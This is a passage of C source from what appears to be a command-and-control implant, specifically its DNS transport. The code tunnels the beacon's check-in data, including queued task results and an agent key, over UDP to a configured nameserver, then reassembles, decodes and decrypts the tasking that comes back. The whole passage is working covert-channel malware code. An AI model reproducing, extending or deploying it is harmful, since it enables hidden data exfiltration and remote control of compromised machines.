                              io->tag, got);
                    break; /* short or empty: end of the response */
                }
                api.Sleep(DNS_FETCH_PACING_MS);
            }
            if (rc != 0) {
                break;
            }
            /* Validate the reassembly against the declared total (a
             * short/empty chunk that ends the response EARLY - before the
             * declared size - is the same protocol error as a long one). */
            size_t expected = dns_response_total_chars(&resp_stream);
            if (expected == 0 || resp_stream.len == expected) {
                break; /* undecodable header: trust the legacy heuristic */
            }
            debug_log("%s: response reassembly mismatch (%lu chars, declared "
                      "%lu) - refetching from chunk 0",
                      io->tag, (unsigned long)resp_stream.len,
                      (unsigned long)expected);
            sb_free(&resp_stream);
            sb_init(&resp_stream);
            resp_data_chunks = 0;
            total_chars = 0;
            fetch_from = 0;
            if (io->drain) {
                io->drain(io->ctx); /* stale datagrams: UDP beacon only */
            }
        }
    }

    if (rc == 0) {
        size_t out_len = 0;
        unsigned char *decoded =
            profile_decode(DNS_ENC_CUR, resp_stream.data ? resp_stream.data : "",
                           resp_stream.len, &out_len);
        if (!decoded) {
            debug_log("%s: response encoding mismatch (%lu chars)", io->tag,
                      (unsigned long)resp_stream.len);
            rc = -1;
        } else if (HALITE_PROFILE_CRYPT_PRESENT) {
            /* crypt: the decoded stream is nonce||ct of the whole frame. */
            const uint8_t *key;
            profile_crypt_key(&key);
            char *body_out = (char *)xmalloc(out_len + 1);
            if (!body_out) {
                xfree(decoded);
                debug_log("%s: out of memory decrypting response", io->tag);
                rc = -1;
            } else {
                long flen = wirecrypt_decrypt(HALITE_PROFILE_CRYPT_MODE, key,
                                              decoded, out_len,
                                              (uint8_t *)body_out);
                xfree(decoded);
                if (flen < 0) {
                    xfree(body_out);
                    debug_log("%s: response crypt unit too short", io->tag);
                    rc = -1;
                } else {
                    body_out[flen] = '\0';
                    resp->status = 200;
                    resp->body = body_out;
                    resp->body_len = (size_t)flen;
                }
            }
        } else {
            char *body_out = (char *)xmalloc(out_len + 1);
            if (!body_out) {
                xfree(decoded);
                debug_log("%s: out of memory copying response body", io->tag);
                rc = -1;
            } else {
                memcpy(body_out, decoded, out_len);
                body_out[out_len] = '\0';
                xfree(decoded);
                resp->status = 200;
                resp->body = body_out;
                resp->body_len = out_len;
            }
        }
    } else {
        debug_log("%s: exchange failed (rc=%d)", io->tag, rc);
    }

    sb_free(&resp_stream);
    xfree(stream);
    return rc;
}

/* ---- UDP beacon transport (the engine's datagram I/O) ---- */

typedef struct {
    SOCKET s;
    const struct sockaddr *srv;
    int srv_len;
    unsigned short tid; /* the exchange's transaction id (parse check) */
} dns_udp_ctx;

static int dns_udp_query(void *vctx, const unsigned char *query,
                         size_t query_len, strbuf *chars_out)
{
    const dns_udp_ctx *ctx = (const dns_udp_ctx *)vctx;
    return dns_send_query(ctx->s, ctx->srv, ctx->srv_len, ctx->tid, query,
                          query_len, chars_out);
}

static void dns_udp_drain(void *vctx)
{
    dns_drain_replies(((const dns_udp_ctx *)vctx)->s);
}

static int dns_post(const implant_config *cfg, const void *body,
                    size_t body_len, const char *agent_key,
                    transport_response *resp)
{
    /* Winsock is up: the beacon loop called the vtable's init() once - but
     * a failed init is not fatal, so re-check the slots before use. */
    if (!net_ws_ok()) {
        debug_log("dns: ws2_32 slots unresolved");
        return -1;
    }
    /* The agent key rides inside the body as a WIRE_CI_KEY TLV (the DNS
     * envelope has no headers the server reads); agent_key is HTTP-only. */
    (void)agent_key;

    /* One UDP socket per exchange: the first sendto binds its ephemeral
     * port, so the source stays stable for the whole exchange (the server
     * correlates sessions by (client ip, sid) regardless). */
    SOCKET s = api.socket(AF_INET, SOCK_DGRAM, IPPROTO_UDP);
    if (s == INVALID_SOCKET) {
        debug_log("dns: socket() failed (err=%d)", api.WSAGetLastError());
        return -1;
    }
    net_sock_no_inherit(s); /* task children must not inherit the endpoint */
    /* Resolve the nameserver (IPv4 literal fast path, getaddrinfo
     * fallback - an unchecked inet_pton used to leave a DNS name at
     * 0.0.0.0). */
    struct sockaddr_storage srv_storage;
    int srv_len = 0;
    if (net_resolve(cfg->host, cfg->port, SOCK_DGRAM, &srv_storage,
                    &srv_len) != 0) {
        debug_log("dns: cannot resolve nameserver %s", cfg->host);
        api.closesocket(s);
        return -1;
    }
    const struct sockaddr *srv = (const struct sockaddr *)&srv_storage;

    DWORD timeout = DNS_QUERY_TIMEOUT_MS;
    api.setsockopt(s, SOL_SOCKET, SO_RCVTIMEO, (const char *)&timeout,
               sizeof(timeout));

    char dest[300]; /* host:port for the engine's exchange-start line */
    snprintf(dest, sizeof(dest), "%s:%d", cfg->host, cfg->port);
    dns_udp_ctx ctx;
    ctx.s = s;
    ctx.srv = srv;
    ctx.srv_len = srv_len;
    ctx.tid = (unsigned short)(rand() & 0xFFFF);
    dns_io io = {
        .tag        = "dns",
        .dest       = dest,
        .send_query = dns_udp_query,
        .drain      = dns_udp_drain,
        .ctx        = &ctx,
    };
    int rc = dns_exchange(cfg, ctx.tid, &io, body, body_len, resp);
    api.closesocket(s);
    return rc;
}

static void dns_free_response(transport_response *resp)
{
    if (resp) {
        xfree(resp->body);
        resp->body = NULL;
        resp->body_len = 0;
        resp->status = 0;
    }
}

/* The DNS request cap: build_checkin_body clips queued results to fit one
 * exchange (docs/protocol.md). */
static size_t dns_request_limit(void)
{
    return DNS_MAX_REQUEST;
}

const implant_transport transport_dns = {
    .name            = "dns",
    .init            = net_wsa_init,
    .post            = dns_post,
    .free_response   = dns_free_response,
    .request_limit   = dns_request_limit,
};
